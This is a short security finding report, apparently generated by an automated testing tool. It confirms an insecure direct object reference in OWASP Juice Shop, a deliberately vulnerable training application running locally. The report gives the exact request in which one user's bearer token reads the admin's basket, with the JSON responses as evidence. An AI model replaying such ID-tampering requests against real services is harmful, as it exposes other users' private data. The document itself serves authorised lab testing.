Security finding owasp-012-finding (full report)
Title: OWASP Juice Shop: Basket IDOR ("View Basket")
Vulnerability class: idor
Target: http://127.0.0.1:4012
Endpoint / component: GET /rest/basket/{id}
Severity: medium
Verdict: confirmed
Proof of concept:
  Reproduction: GET http://127.0.0.1:4012/rest/basket/1 with header "Authorization: Bearer tok_jim" (Jim's own basket is id 2)
  Observed side effect: IDOR CONFIRMED: Jim read the admin's basket (cross-user object access).
  Tool: single-target PoC via GuardedRunner
  Evidence:
    -- Jim reads his OWN basket (id=2): expected:
    {"status":"success","requestedBy":"jim@juice-sh.op","data":{"id":2,"Products":[{"product":"Apple Juice (1000ml)","qty":2}]}}
    -- Jim reads the ADMIN's basket (id=1): THE ATTACK:
       {"status":"success","requestedBy":"jim@juice-sh.op","data":{"id":1,"Products":[{"product":"OWASP Juice Shop Coupon (secret admin promo)","qty":1},{"product":"Melon Bike (54% off voucher)","qty":1}]}}
    >>> IDOR CONFIRMED: Jim read the admin's basket (cross-user object access).
